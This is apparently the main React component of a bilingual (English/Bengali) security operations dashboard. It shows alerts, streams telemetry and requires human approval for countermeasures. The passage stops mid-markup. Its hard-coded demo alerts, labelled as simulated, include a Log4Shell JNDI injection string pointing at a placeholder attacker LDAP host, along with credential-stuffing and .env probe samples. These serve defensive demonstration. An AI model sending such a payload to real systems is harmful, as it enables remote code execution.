import React, { Suspense, lazy, useState, useEffect, useRef, useCallback } from "react";
import { Header } from "./components/Header";
import { AlertList } from "./components/AlertList";
import { SelectedAlertPanel, type AuditConfirmation } from "./components/SelectedAlertPanel";
import { NotFoundPage } from "./components/NotFoundPage";
import { AuthDialog } from "./components/AuthDialog";
import type { SecurityEvent, Incident, ConnectedDevice } from "./types";
import { getDeviceId, getDeviceName, getResolvedDeviceInfo } from "./utils/deviceInfo";
import { Shield, Lock, Cpu, BookOpen, ShieldAlert, Sparkles, AlertTriangle } from "lucide-react";

const AuditLogDrawer = lazy(() =>
  import("./components/AuditLogDrawer").then((m) => ({ default: m.AuditLogDrawer }))
);
const HandoverReportModal = lazy(() =>
  import("./components/HandoverReportModal").then((m) => ({ default: m.HandoverReportModal }))
);
const PitchDeckModal = lazy(() =>
  import("./components/PitchDeckModal").then((m) => ({ default: m.PitchDeckModal }))
);
const ShortcutsModal = lazy(() =>
  import("./components/ShortcutsModal").then((m) => ({ default: m.ShortcutsModal }))
);
const ConnectedDevicesModal = lazy(() =>
  import("./components/ConnectedDevicesModal").then((m) => ({ default: m.ConnectedDevicesModal }))
);
const EventDetailDrawer = lazy(() =>
  import("./components/EventDetailDrawer").then((m) => ({ default: m.EventDetailDrawer }))
);

const isHttps = typeof window !== "undefined" && window.location.protocol === "https:";
const defaultHost = typeof window !== "undefined" && window.location.hostname ? window.location.hostname : "localhost";
const isStaticCloudHost =
  typeof window !== "undefined" &&
  !import.meta.env.VITE_API_BASE &&
  (window.location.hostname.endsWith(".vercel.app") || window.location.hostname.endsWith(".pages.dev"));
const API_BASE = import.meta.env.VITE_API_BASE || (isHttps ? `https://${defaultHost}:8000` : `http://${defaultHost}:8000`);
const WS_URL = import.meta.env.VITE_WS_URL || (isHttps ? `wss://${defaultHost}:8000/stream` : `ws://${defaultHost}:8000/stream`);
const CURRENT_YEAR = new Date().getFullYear();
const jsonHeaders: Record<string, string> = { "Content-Type": "application/json" };

const DEMO_EVENT_SUITE: Array<{
  source: "honeypot" | "ratelimiter" | "scanner" | "analyst";
  severity: "critical" | "high" | "medium" | "low" | "info";
  type: string;
  details: Record<string, any>;
  analyst: any;
}> = [
  // 1. Critical Severity: Remote Code Execution / JNDI Log4j Exploit
  {
    source: "honeypot",
    severity: "critical",
    type: "jndi_injection",
    details: {
      source_ip: "198.51.100.23",
      payload: "${jndi:ldap://198.51.100.23:1389/Exploit}",
      target_service: "auth-gateway",
      path: "/api/v1/auth/login",
      cve: "CVE-2021-44228"
    },
    analyst: {
      narrative_en: "Critical Remote Code Execution attempt detected matching Log4Shell (CVE-2021-44228). Adversary delivered obfuscated JNDI lookup strings to auth-gateway.",
      narrative_bn: "লগফরশেল (CVE-2021-44228) শোষণ করে রিমোট কোড এক্সিকিউশনের জরুরি আক্রমণ শনাক্ত হয়েছে। অবিলম্বে নেটওয়ার্ক ড্রপ কার্যকর করার সুপারিশ করা হচ্ছে।",
      confidence: 0.99,
      severity: "critical",
      mitre_technique: "T1190",
      citations: ["T1190"],
      recommended_action: "Isolate target gateway interface and block originating IP 198.51.100.23 at border router.",
      requires_human_approval: true,
      provider: "deterministic-offline-rag"
    }
  },
  // 2. High Severity: Active Brute Force Credential Burst
  {
    source: "honeypot",
    severity: "high",
    type: "brute_force_suspected",
    details: {
      source_ip: "198.51.100.189",
      username_tried: "admin",
      password_tried: "[REDACTED_CREDENTIAL]",
      attempts_in_window: 8,
      simulated_surface: "fake_admin_login"
    },
    analyst: {
      narrative_en: "High-frequency credential stuffing detected targeting simulated administrative login surface. Adversary attempted 8 unauthorized password permutations within a 30-second window.",
      narrative_bn: "সিমুলেটেড প্রশাসনিক লগইন পৃষ্ঠ লক্ষ্য করে উচ্চ-ফ্রিকোয়েন্সি ক্রেডেনশিয়াল স্টাফিং শনাক্ত হয়েছে। আক্রমণকারী ৩০-সেকেন্ডের উইন্ডোর মধ্যে ৮টি অননুমোদিত পাসওয়ার্ড চেষ্টা করেছে।",
      confidence: 0.86,
      severity: "high",
      mitre_technique: "T1110.001",
      citations: ["T1110.001", "CWE-307"],
      recommended_action: "Block source IP at perimeter edge firewall and enforce multi-factor authentication (MFA).",
      requires_human_approval: true,
      provider: "deterministic-offline-rag"
    }
  },
  // 3. Medium Severity: API Flooding / Rate Limit Violation
  {
    source: "ratelimiter",
    severity: "medium",
    type: "rate_limit_violation",
    details: {
      source_ip: "203.0.113.42",
      path: "/api/v1/checkout",
      count: 42,
      limit: 20,
      window: "10s",
      action: "temporary_block_30s"
    },
    analyst: {
      narrative_en: "Volumetric request surge intercepted by API Abuse Guard exceeding rate threshold (42 requests / 10s). Source temporarily throttled pursuant to CWE-400.",
      narrative_bn: "এপিআই অ্যাবিউজ গার্ড নির্ধারিত সীমা অতিক্রমকারী অতিরিক্ত অনুরোধ (৪২টি / ১০ সেকেন্ড) প্রতিরোধ করেছে এবং সাময়িক ট্র্যাফিক নিয়ন্ত্রণ আরোপ করেছে।",
      confidence: 0.92,
      severity: "medium",
      mitre_technique: "T1499.002",
      citations: ["T1499.002", "CWE-400"],
      recommended_action: "Apply progressive rate-limiting and verify if client IP belongs to an automated scraper.",
      requires_human_approval: true,
      provider: "deterministic-offline-rag"
    }
  },
  // 4. Low Severity: Internal Subnet Reconnaissance & Open Port Probe
  {
    source: "scanner",
    severity: "low",
    type: "recon_probe",
    details: {
      source_ip: "10.0.0.15",
      target_port: 8080,
      protocol: "tcp",
      state: "open",
      banner: "Apache/2.4.41 (Ubuntu)",
      allowlist_verified: true
    },
    analyst: {
      narrative_en: "Internal subnet vulnerability scan detected open TCP port 8080 on authorized host 10.0.0.15. No active exploitation detected.",
      narrative_bn: "অভ্যন্তরীণ নেটওয়ার্ক স্ক্যানে অনুমোদিত হোস্ট ১০.০.০.১৫ এর পোর্ট ৮০৮০ খোলা পাওয়া গেছে। কোনো সক্রিয় শোষণের লক্ষণ নেই।",
      confidence: 0.89,
      severity: "low",
      mitre_technique: "T1595.002",
      citations: ["T1595.002", "CWE-200"],
      recommended_action: "Maintain routine firewall segmentation and review exposed service banner.",
      requires_human_approval: false,
      provider: "deterministic-offline-rag"
    }
  },
  // 5. Medium Severity: Sensitive File Reconnaissance (.env path lure)
  {
    source: "honeypot",
    severity: "medium",
    type: "recon_probe",
    details: {
      source_ip: "172.16.0.88",
      target_path: "/.env",
      method: "GET",
      user_agent: "python-requests/2.28.1",
      attempts: 1
    },
    analyst: {
      narrative_en: "Reconnaissance probe intercepted attempting to access sensitive environment file (/.env). Adversary mapping credentials.",
      narrative_bn: "সংবেদনশীল এনভায়রনমেন্ট ফাইল (/.env) অ্যাক্সেসের অনুসন্ধান ট্র্যাপে ধরা পড়েছে। আক্রমণকারী কনফিগারেশন অনুসন্ধানের চেষ্টা চালাচ্ছে।",
      confidence: 0.91,
      severity: "medium",
      mitre_technique: "T1595.002",
      citations: ["T1595.002", "CWE-200"],
      recommended_action: "Ensure zero file exposure on perimeter web servers.",
      requires_human_approval: false,
      provider: "deterministic-offline-rag"
    }
  },
  // 6. Info Severity: Routine Operational Telemetry
  {
    source: "scanner",
    severity: "info",
    type: "service_identified",
    details: {
      source_ip: "10.0.0.22",
      service: "https",
      port: 443,
      tls_version: "TLSv1.3",
      cert_valid: true
    },
    analyst: {
      narrative_en: "Routine perimeter telemetry: Verified valid TLS 1.3 configuration on perimeter gateway. System operational.",
      narrative_bn: "স্বাভাবিক সিস্টেম টেলিমেট্রি: পেরিমিটার গেটওয়েতে টিএলএস ১.৩ কনফিগারেশন যাচাইকৃত ও কার্যকর রয়েছে।",
      confidence: 0.95,
      severity: "info",
      mitre_technique: "T1046",
      citations: ["T1046"],
      recommended_action: "Continue routine passive telemetry monitoring.",
      requires_human_approval: false,
      provider: "deterministic-offline-rag"
    }
  }
];

export const App: React.FC = () => {
  const [events, setEvents] = useState<SecurityEvent[]>([]);
  const [incidents, setIncidents] = useState<Incident[]>([]);
  const [selectedEvent, setSelectedEvent] = useState<SecurityEvent | null>(null);
  const [wsConnected, setWsConnected] = useState<boolean>(false);
  const [globalLanguage, setGlobalLanguage] = useState<"en" | "bn">(() => {
    try {
      return typeof window !== "undefined" && localStorage.getItem("prohori_lang") === "bn" ? "bn" : "en";
    } catch {
      return "en";
    }
  });
  const [approvedMap, setApprovedMap] = useState<Record<string, AuditConfirmation>>({});
  const [isAuditOpen, setIsAuditOpen] = useState<boolean>(false);
  const [isHandoverOpen, setIsHandoverOpen] = useState<boolean>(false);
  const [isPitchDeckOpen, setIsPitchDeckOpen] = useState<boolean>(false);
  const [isShortcutsOpen, setIsShortcutsOpen] = useState<boolean>(false);
  const [isRawDrawerOpen, setIsRawDrawerOpen] = useState<boolean>(false);
  const [isLocalSovereignty, setIsLocalSovereignty] = useState<boolean>(true);
  const [activeProvider, setActiveProvider] = useState<string>("deterministic-offline-rag");
  const [activeMobileTab, setActiveMobileTab] = useState<"alerts" | "analysis">("alerts");
  const [isMobile, setIsMobile] = useState<boolean>(false);
  const [isNotFound] = useState<boolean>(() => {
    if (typeof window === "undefined") return false;
    const path = window.location.pathname;
    return path !== "/" && path !== "" && path !== "/index.html";
  });
  const [connectedDevices, setConnectedDevices] = useState<ConnectedDevice[]>([]);
  const [isDevicesModalOpen, setIsDevicesModalOpen] = useState<boolean>(false);
  const [currentDeviceId] = useState<string>(() => getDeviceId());
  const [localIp, setLocalIp] = useState<string>("");
  const [defaultGateway, setDefaultGateway] = useState<string | null>(null);
  const [subnet, setSubnet] = useState<string>("");

  // Authentication & honest demo/offline state tracking
  const [authRequired, setAuthRequired] = useState<boolean>(false);
  const [authenticated, setAuthenticated] = useState<boolean>(!isStaticCloudHost);
  const [demoModeBackend, setDemoModeBackend] = useState<boolean>(false);
  const [isAuthDialogOpen, setIsAuthDialogOpen] = useState<boolean>(false);
  const [backendOffline, setBackendOffline] = useState<boolean>(isStaticCloudHost);
  const [uiStatusError, setUiStatusError] = useState<string | null>(null);

  const wsRef = useRef<WebSocket | null>(null);
  const demoIndexRef = useRef<number>(0);

  // Sync persisted language choice and document <html lang> attribute
  useEffect(() => {
    if (typeof document !== "undefined") {
      document.documentElement.lang = globalLanguage;
    }
    try {
      if (typeof window !== "undefined") {
        localStorage.setItem("prohori_lang", globalLanguage);
      }
    } catch {}
  }, [globalLanguage]);

  // Responsive mobile detector
  useEffect(() => {
    const checkMobile = () => {
      setIsMobile(window.innerWidth <= 900);
    };
    checkMobile();
    window.addEventListener("resize", checkMobile);
    return () => window.removeEventListener("resize", checkMobile);
  }, []);

  const checkSession = useCallback(async (): Promise<boolean> => {
    if (isStaticCloudHost) {
      setBackendOffline(true);
      setAuthenticated(false);
      return false;
    }
    try {
      const resp = await fetch(`${API_BASE}/auth/session`, { credentials: "include" });
      if (!resp.ok) {
        setBackendOffline(true);
        return false;
      }
      const data = await resp.json();
      setBackendOffline(false);
      setAuthRequired(Boolean(data.auth_required));
      setDemoModeBackend(Boolean(data.demo_mode));
      const isOk = Boolean(data.authenticated);
      setAuthenticated(isOk);
      if (data.auth_required && !isOk) {
        setIsAuthDialogOpen(true);
      }
      return isOk;
    } catch {
      setBackendOffline(true);
      return false;
    }
  }, []);

  // 1. Fetch initial telemetry, devices, and sovereignty status
  const fetchTelemetry = useCallback(async () => {
    if (isStaticCloudHost) return;
    try {
      const [eventsRes, incRes, sovRes, devicesRes] = await Promise.all([
        fetch(`${API_BASE}/events?limit=100`, { credentials: "include" }),
        fetch(`${API_BASE}/analyst/incidents`, { credentials: "include" }),
        fetch(`${API_BASE}/sovereignty/status`, { credentials: "include" }).catch(() => null),
        fetch(`${API_BASE}/devices`, { credentials: "include" }).catch(() => null)
      ]);

      if (eventsRes.status === 401 || incRes.status === 401) {
        setAuthRequired(true);
        setAuthenticated(false);
        setIsAuthDialogOpen(true);
        setBackendOffline(false);
        return;
      }

      setBackendOffline(false);

      if (devicesRes && devicesRes.ok) {
        const devData = await devicesRes.json();
        if (devData.devices) setConnectedDevices(devData.devices);
        if (devData.local_ip) setLocalIp(devData.local_ip);
        if (devData.default_gateway !== undefined) setDefaultGateway(devData.default_gateway);
        if (devData.subnet) setSubnet(devData.subnet);
      }

      if (eventsRes.ok) {
        const data = await eventsRes.json();
        const evList: SecurityEvent[] = data.events || [];
        setEvents(evList);
        // Default select newest event if none selected
        setSelectedEvent((prev) => {
          if (!prev && evList.length > 0) return evList[0];
          if (prev) {
            const updated = evList.find((e) => e.id === prev.id);
            return updated || (evList[0] ?? null);
          }
          return null;
        });
      }

      if (incRes.ok) {
        const incData = await incRes.json();
        setIncidents(incData.incidents || []);
      }

      if (sovRes && sovRes.ok) {
        const sovData = await sovRes.json();
        setIsLocalSovereignty(sovData.sovereignty_mode === "BANGLADESH_ON_PREM_ONLY" || sovData.sovereignty_mode === "LOCAL_SOVEREIGNTY");
        if (sovData.active_llm_backend) {
          if (sovData.active_llm_backend === "ollama") {
            setActiveProvider("ollama-local (llama3.2)");
          } else if (sovData.active_llm_backend === "offline") {
            setActiveProvider("deterministic-offline-rag");
          } else {
            setActiveProvider(sovData.active_llm_backend);
          }
        }
      }
    } catch (err) {
      console.warn("Could not fetch telemetry from API:", err);
      setBackendOffline(true);
    }
  }, []);

  // 2. Establish session check & live WebSocket stream with automatic keepalive heartbeat
  useEffect(() => {
    let isMounted = true;
    let retryTimeout: ReturnType<typeof setTimeout> | undefined;
    let pingInterval: ReturnType<typeof setInterval> | undefined;
    let pollInterval: ReturnType<typeof setInterval> | undefined;
    let reconnectAttempt = 0;

    const connectWs = () => {
      if (!isMounted || isStaticCloudHost) return;
      try {
        if (wsRef.current && wsRef.current.readyState === WebSocket.OPEN) {
          try {
            wsRef.current.close();
          } catch {}
        }

        const ws = new WebSocket(WS_URL);
        wsRef.current = ws;

        ws.onopen = () => {
          if (!isMounted) return;
          reconnectAttempt = 0;
          setWsConnected(true);
          setBackendOffline(false);

          // Register client device session immediately on connect, then refine if Client Hints reveals phone/PC model
          try {
            ws.send(
              JSON.stringify({
                type: "register_device",
                device_id: currentDeviceId,
                device_name: getDeviceName(),
                user_agent: navigator.userAgent
              })
            );
            getResolvedDeviceInfo()
              .then((resolved) => {
                if (resolved.deviceModel && ws.readyState === WebSocket.OPEN) {
                  ws.send(
                    JSON.stringify({
                      type: "register_device",
                      device_id: currentDeviceId,
                      device_name: resolved.deviceName,
                      device_model: resolved.deviceModel,
                      user_agent: navigator.userAgent
                    })
                  );
                }
              })
              .catch(() => {});
          } catch {}

          // Establish periodic heartbeat every 15s to prevent idle socket timeouts
          if (pingInterval) clearInterval(pingInterval);
          pingInterval = setInterval(() => {
            if (ws.readyState === WebSocket.OPEN) {
              try {
                ws.send(
                  JSON.stringify({
                    type: "heartbeat",
                    device_id: currentDeviceId
                  })
                );
              } catch {}
            }
          }, 15000);
        };

        ws.onmessage = (event) => {
          if (event.data === "pong" || event.data === "ping") {
            return;
          }
          try {
            const data = JSON.parse(event.data);
            if (data.type === "connection_established") {
              if (data.devices) setConnectedDevices(data.devices);
              if (data.local_ip) setLocalIp(data.local_ip);
              if (data.default_gateway !== undefined) setDefaultGateway(data.default_gateway);
              if (data.subnet) setSubnet(data.subnet);
            } else if (data.type === "device_list_update") {
              if (data.devices) setConnectedDevices(data.devices);
              if (data.local_ip) setLocalIp(data.local_ip);
              if (data.default_gateway !== undefined) setDefaultGateway(data.default_gateway);
              if (data.subnet) setSubnet(data.subnet);
            } else if (data.type === "new_event" && data.event) {
              setEvents((prev) => [data.event, ...prev.filter((e) => e.id !== data.event.id)]);
              setSelectedEvent(data.event);
              fetch(`${API_BASE}/analyst/incidents`, { credentials: "include" })
                .then((r) => (r.ok ? r.json() : null))
                .then((d) => {
                  if (d?.incidents) setIncidents(d.incidents);
                })
                .catch(() => {});
            } else if ((data.type === "event_enriched" || data.type === "event_updated") && data.event) {
              setEvents((prev) =>
                prev.map((e) => (e.id === data.event.id ? data.event : e))
              );
              setSelectedEvent((prev) => (prev?.id === data.event.id ? data.event : prev));
            } else if (data.type === "incident_status_changed" && data.incident_id) {
              setIncidents((prev) =>
                prev.map((i) =>
                  i.incident_id === data.incident_id ? { ...i, status: data.status } : i
                )
              );
            } else if (data.type === "demo_reset") {
              setEvents([]);
              setSelectedEvent(null);
              setIncidents([]);
            }
          } catch (e) {
            console.error("Error processing websocket message:", e);
          }
        };

        ws.onclose = (ev) => {
          if (pingInterval) clearInterval(pingInterval);
          if (isMounted) {
            setWsConnected(false);
            if (ev.code === 1008) {
              setAuthRequired(true);
              setAuthenticated(false);
              return;
            }
            if (retryTimeout) clearTimeout(retryTimeout);
            const backoffMs = Math.min(30000, 3000 * Math.pow(2, reconnectAttempt));
            reconnectAttempt += 1;
            retryTimeout = setTimeout(connectWs, backoffMs);
          }
        };

        ws.onerror = () => {
          try {
            ws.close();
          } catch {}
        };
      } catch {
        if (pingInterval) clearInterval(pingInterval);
        if (isMounted) {
          setWsConnected(false);
          if (retryTimeout) clearTimeout(retryTimeout);
          const backoffMs = Math.min(30000, 3000 * Math.pow(2, reconnectAttempt));
          reconnectAttempt += 1;
          retryTimeout = setTimeout(connectWs, backoffMs);
        }
      }
    };

    const boot = async () => {
      const ok = await checkSession();
      if (!isMounted || !ok) return;
      await fetchTelemetry();
      connectWs();
      pollInterval = setInterval(fetchTelemetry, 10000);
    };

    Promise.resolve().then(boot);

    return () => {
      isMounted = false;
      if (pingInterval) clearInterval(pingInterval);
      if (retryTimeout) clearTimeout(retryTimeout);
      if (pollInterval) clearInterval(pollInterval);
      if (wsRef.current) {
        try {
          wsRef.current.close();
        } catch {}
      }
    };
  }, [checkSession, fetchTelemetry, currentDeviceId, authenticated]);

  // 3. Trigger simulated attack telemetry (real API ingest when connected; explicit labeled preview only when offline)
  const handleTriggerDemo = useCallback(async () => {
    const demoSpec = DEMO_EVENT_SUITE[demoIndexRef.current % DEMO_EVENT_SUITE.length];
    demoIndexRef.current += 1;
    setUiStatusError(null);

    if (!isStaticCloudHost) {
      try {
        const resp = await fetch(`${API_BASE}/events`, {
          method: "POST",
          credentials: "include",
          headers: jsonHeaders,
          body: JSON.stringify({
            source: demoSpec.source,
            severity: demoSpec.severity,
            type: demoSpec.type,
            details: { ...demoSpec.details, simulated_demo: true }
          })
        });

        if (resp.status === 401) {
          setAuthRequired(true);
          setAuthenticated(false);
          setIsAuthDialogOpen(true);
          return;
        }

        if (resp.ok) {
          const newEv = await resp.json();
          setBackendOffline(false);
          setEvents((prev) => [newEv, ...prev.filter((e) => e.id !== newEv.id)]);
          setSelectedEvent(newEv);
          if (isMobile) {
            setActiveMobileTab("analysis");
          }
          return;
        }

        setUiStatusError(`Demo ingest failed (HTTP ${resp.status}).`);
        return;
      } catch (err) {
        console.warn("Backend API unreachable during demo trigger; creating explicitly labelled offline preview sample:", err);
        setBackendOffline(true);
      }
    }

    const simulatedDemoEv: SecurityEvent = {
      id: "demo-sample-" + Date.now(),
      ts: new Date().toISOString(),
      source: demoSpec.source,
      severity: demoSpec.severity,
      type: demoSpec.type,
      details: { ...demoSpec.details, simulated_demo: true, offline_preview: true },
      analyst: demoSpec.analyst,
      isDemoSample: true
    };
    setEvents((prev) => [simulatedDemoEv, ...prev.filter((e) => e.id !== simulatedDemoEv.id)]);
    setSelectedEvent(simulatedDemoEv);
    if (isMobile) {
      setActiveMobileTab("analysis");
    }
  }, [isMobile]);

  // 3b. Reset demo to clean slate (require operator confirmation & do not silently clear if server rejects)
  const handleResetDemo = useCallback(async () => {
    const confirmMsg =
      globalLanguage === "bn"
        ? "বর্তমান সব সতর্কতা এবং ক্যাম্পেইন তালিকা মুছে রিসেট করবেন? (অডিট ট্রেইল সংরক্ষিত থাকবে)"
        : "Reset and clear current alerts and campaigns? (Hash-chained audit log stays intact.)";
    if (typeof window !== "undefined" && typeof window.confirm === "function" && !window.confirm(confirmMsg)) {
      return;
    }
    setUiStatusError(null);
    if (isStaticCloudHost || backendOffline) {
      setEvents((prev) => prev.filter((e) => !e.isDemoSample));
      setSelectedEvent(null);
      return;
    }
    try {
      const resp = await fetch(`${API_BASE}/demo/reset`, {
        method: "POST",
        credentials: "include",
        headers: jsonHeaders
      });
      if (resp.status === 401) {
        setAuthRequired(true);
        setAuthenticated(false);
        setIsAuthDialogOpen(true);
        return;
      }
      if (!resp.ok) {
        setUiStatusError(`Could not reset backend alerts (HTTP ${resp.status}).`);
        return;
      }
      setEvents([]);
      setSelectedEvent(null);
      setIncidents([]);
    } catch (err) {
      console.error("Failed to reset demo:", err);
      setUiStatusError("Backend unreachable: failed to reset database.");
    }
  }, [backendOffline, globalLanguage]);

  // 4. Toggle Data Sovereignty Mode
  const handleToggleSovereignty = useCallback(async () => {
    const nextMode = isLocalSovereignty ? "cloud" : "local";
    try {
      const resp = await fetch(`${API_BASE}/sovereignty/toggle`, {
        method: "POST",
        credentials: "include",
        headers: jsonHeaders,
        body: JSON.stringify({ mode: nextMode })
      });
      if (resp.status === 401) {
        setIsAuthDialogOpen(true);
        return;
      }
      if (resp.ok) {
        const data = await resp.json();
        setIsLocalSovereignty(nextMode === "local");
        setActiveProvider(String(data.active_llm_backend || (nextMode === "local" ? "deterministic-offline-rag" : "cloud-hybrid")));
      } else {
        setUiStatusError(`Failed to toggle sovereignty mode (HTTP ${resp.status}).`);
      }
    } catch (e) {
      console.error("Failed to toggle sovereignty:", e);
      setUiStatusError("Failed to toggle sovereignty mode: backend unreachable.");
    }
  }, [isLocalSovereignty]);

  // 5. Retriage Event
  const handleRetriage = async (eventId: string) => {
    try {
      const resp = await fetch(`${API_BASE}/analyst/triage/${eventId}`, {
        method: "POST",
        credentials: "include"
      });
      if (resp.status === 401) {
        setIsAuthDialogOpen(true);
        return;
      }
      if (resp.ok) {
        const updated = await resp.json();
        setEvents((prev) => prev.map((e) => (e.id === updated.id ? updated : e)));
        setSelectedEvent(updated);
      } else {
        setUiStatusError(`Re-triage failed (HTTP ${resp.status}).`);
      }
    } catch (err) {
      console.error("Retriage request failed:", err);
      setUiStatusError("Re-triage failed: backend API unreachable.");
    }
  };

  // 6. Human-in-the-Loop Countermeasure Approval (NEVER fabricate local enforcement on API failure)
  const handleApproveDefense = async (
    actionId: string,
    target: string,
    actionType: string
  ): Promise<AuditConfirmation | void> => {
    if (isStaticCloudHost) {
      throw new Error("Static demo preview: connect a Prohori API backend to enforce live firewall blocks.");
    }
    let resp: Response;
    try {
      resp = await fetch(`${API_BASE}/audit/approve`, {
        method: "POST",
        credentials: "include",
        headers: jsonHeaders,
        body: JSON.stringify({
          action_id: actionId,
          target: target,
          action_type: actionType,
          operator_id: "SOC_CONSOLE_OPERATOR"
        })
      });
    } catch {
      setBackendOffline(true);
      throw new Error("Backend API unreachable: countermeasure was NOT applied and no audit entry was recorded.");
    }

    if (resp.status === 401) {
      setAuthRequired(true);
      setAuthenticated(false);
      setIsAuthDialogOpen(true);
      throw new Error("Sign-in required before enforcing countermeasures.");
    }

    if (!resp.ok) {
      let detail = `Approval failed (HTTP ${resp.status})`;
      try {
        const errBody = await resp.json();
        if (errBody?.detail) detail = String(errBody.detail);
      } catch {}
      throw new Error(detail);
    }

    const data: AuditConfirmation = await resp.json();
    const actionKey = selectedEvent ? `${selectedEvent.id}_${target}` : actionId;
    setApprovedMap((prev) => ({
      ...prev,
      [actionKey]: data,
      [actionId]: data
    }));
    fetchTelemetry();
    return data;
  };

  // 6.5. Trigger On-Demand LAN Device Sweep
  const handleTriggerLanScan = useCallback(async () => {
    const res = await fetch(`${API_BASE}/devices/scan`, {
      method: "POST",
      credentials: "include"
    });
    if (res.status === 401) {
      setIsAuthDialogOpen(true);
      throw new Error("Authentication required for LAN scan.");
    }
    if (!res.ok) {
      throw new Error(`LAN scan returned HTTP ${res.status}`);
    }
    const data = await res.json();
    if (data.devices) setConnectedDevices(data.devices);
    if (data.local_ip) setLocalIp(data.local_ip);
    if (data.default_gateway !== undefined) setDefaultGateway(data.default_gateway);
    if (data.subnet) setSubnet(data.subnet);
  }, []);

  const handleSaveDeviceLabel = useCallback(
    async (payload: { mac_address?: string; ip_address?: string; label: string }) => {
      const res = await fetch(`${API_BASE}/devices/label`, {
        method: "PUT",
        headers: { "Content-Type": "application/json" },
        credentials: "include",
        body: JSON.stringify(payload)
      });
      if (res.status === 401) {
        setIsAuthDialogOpen(true);
        throw new Error("Sign in required to rename devices.");
      }
      if (!res.ok) {
        let msg = `Rename failed (HTTP ${res.status})`;
        try {
          const err = await res.json();
          if (err?.detail) msg = typeof err.detail === "string" ? err.detail : msg;
        } catch {}
        throw new Error(msg);
      }
      const data = await res.json();
      if (data.devices) setConnectedDevices(data.devices);
      if (data.local_ip) setLocalIp(data.local_ip);
      if (data.default_gateway !== undefined) setDefaultGateway(data.default_gateway);
      if (data.subnet) setSubnet(data.subnet);
    },
    []
  );

  const handleSignOut = async () => {
    try {
      await fetch(`${API_BASE}/auth/logout`, { method: "POST", credentials: "include" });
    } catch {}
    setAuthenticated(false);
    setWsConnected(false);
    setEvents([]);
    setSelectedEvent(null);
    setIncidents([]);
    setConnectedDevices([]);
    if (authRequired) setIsAuthDialogOpen(true);
  };

  // 7. Global Accessible Keyboard Shortcuts
  useEffect(() => {
    const handleKeyDown = (e: KeyboardEvent) => {
      if (e.target instanceof HTMLInputElement || e.target instanceof HTMLTextAreaElement) {
        return;
      }
      if (e.key === "Escape") {
        setIsAuditOpen(false);
        setIsPitchDeckOpen(false);
        setIsShortcutsOpen(false);
        setIsRawDrawerOpen(false);
        setIsDevicesModalOpen(false);
      } else if (e.key === "?" || (e.shiftKey && e.key === "/")) {
        e.preventDefault();
        setIsShortcutsOpen((prev) => !prev);
      } else if (e.shiftKey && e.key === "D") {
        e.preventDefault();
        handleTriggerDemo();
      } else if (e.shiftKey && e.key === "S") {
        e.preventDefault();
        handleToggleSovereignty();
      } else if (e.shiftKey && e.key === "A") {
        e.preventDefault();
        setIsAuditOpen((prev) => !prev);
      } else if (e.shiftKey && e.key === "P") {
        e.preventDefault();
        setIsPitchDeckOpen((prev) => !prev);
      } else if (e.shiftKey && e.key === "W") {
        e.preventDefault();
        setIsDevicesModalOpen((prev) => !prev);
      } else if (e.shiftKey && e.key === "L") {
        e.preventDefault();
        setGlobalLanguage((prev) => (prev === "en" ? "bn" : "en"));
      } else if (e.shiftKey && e.key === "R") {
        e.preventDefault();
        handleResetDemo();
      }
    };
    window.addEventListener("keydown", handleKeyDown);
    return () => window.removeEventListener("keydown", handleKeyDown);
  }, [handleTriggerDemo, handleResetDemo, handleToggleSovereignty]);

  const isBn = globalLanguage === "bn";
  const hasDemoSamples = events.some((ev) => Boolean(ev.isDemoSample || ev.details?.simulated_demo));
  const showDemoOrOfflineBanner = isStaticCloudHost || backendOffline || hasDemoSamples || (authRequired && !authenticated);

  if (isNotFound) {
    return <NotFoundPage isBn={isBn} />;
  }

  return (
    <div className="soc-container">
      {/* 1. Top Simplified Header */}
      <Header
        wsConnected={wsConnected}
        globalLanguage={globalLanguage}
        setGlobalLanguage={setGlobalLanguage}
        onTriggerDemo={handleTriggerDemo}
        onResetDemo={handleResetDemo}
        onOpenAudit={() => setIsAuditOpen(true)}
        onOpenHandover={() => setIsHandoverOpen(true)}
        onOpenPitchDeck={() => setIsPitchDeckOpen(true)}
        isLocalSovereignty={isLocalSovereignty}
        onToggleSovereignty={handleToggleSovereignty}
        onOpenShortcuts={() => setIsShortcutsOpen(true)}
        activeProvider={activeProvider}
        apiBase={API_BASE}
        connectedDevicesCount={connectedDevices.length}
        atRiskDevicesCount={
          connectedDevices.filter(
            (d) =>
              d.risk_level === "critical" ||
              d.risk_level === "high" ||
              Boolean(d.is_vulnerable) ||
              Boolean(d.active_incident_id)
          ).length
        }
        onOpenConnectedDevices={() => setIsDevicesModalOpen(true)}
        authenticated={authenticated}
        authRequired={authRequired}
        backendOffline={isStaticCloudHost || backendOffline}
        onOpenSignIn={() => setIsAuthDialogOpen(true)}
        onSignOut={handleSignOut}
      />

      {/* Explicit Demo / Offline / Auth Status Banner (P0-4 honesty requirement) */}
      {showDemoOrOfflineBanner && (
        <div
          role="status"
          style={{
            marginBottom: "14px",
            padding: "10px 16px",
            borderRadius: "8px",
            background: "var(--cream)",
            border: "2px solid var(--coral)",
            color: "var(--navy)",
            display: "flex",
            alignItems: "center",
            justifyContent: "space-between",
            flexWrap: "wrap",
            gap: "10px",
            fontSize: "13px",
            fontWeight: 700
          }}
        >
          <div style={{ display: "flex", alignItems: "center", gap: "8px" }}>
            <AlertTriangle size={16} color="var(--coral)" />
            <span>
              {isStaticCloudHost
                ? isBn
                  ? "স্ট্যাটিক ডেমো প্রিভিউ — লাইভ ব্যাকএন্ড সংযুক্ত নেই; প্রদর্শিত সতর্কতাগুলো শুধুমাত্র নমুনা।"
                  : "STATIC DEMO PREVIEW — Deployed without a live backend API; simulated sample alerts only."
                : authRequired && !authenticated
                ? isBn
                  ? "প্রবেশাধিকার প্রয়োজন — লাইভ সতর্কতা ও ডিভাইস দেখতে অনুগ্রহ করে অপারেটর API কী দিয়ে সাইন ইন করুন।"
                  : "SIGN-IN REQUIRED — Operator authentication is active; sign in with PROHORI_API_KEY to view live telemetry."
                : backendOffline
                ? isBn
                  ? "ব্যাকএন্ড সংযোগ বিচ্ছিন্ন (DEMO DATA) — প্রহরী API পাওয়া যাচ্ছে না; নিচের ডেমো তথ্য নমুনা মাত্র।"
                  : "DEMO DATA — Backend API not connected; alerts shown below are simulated preview samples."
                : isBn
                ? "নমুনা ডেমো সতর্কতা প্রদর্শিত হচ্ছে।"
                : "DEMO DATA — Explicitly simulated sample alerts are active in this view."}
            </span>
          </div>
          {authRequired && !authenticated && !isStaticCloudHost && (
            <button
              type="button"
              onClick={() => setIsAuthDialogOpen(true)}
              className="btn"
              style={{
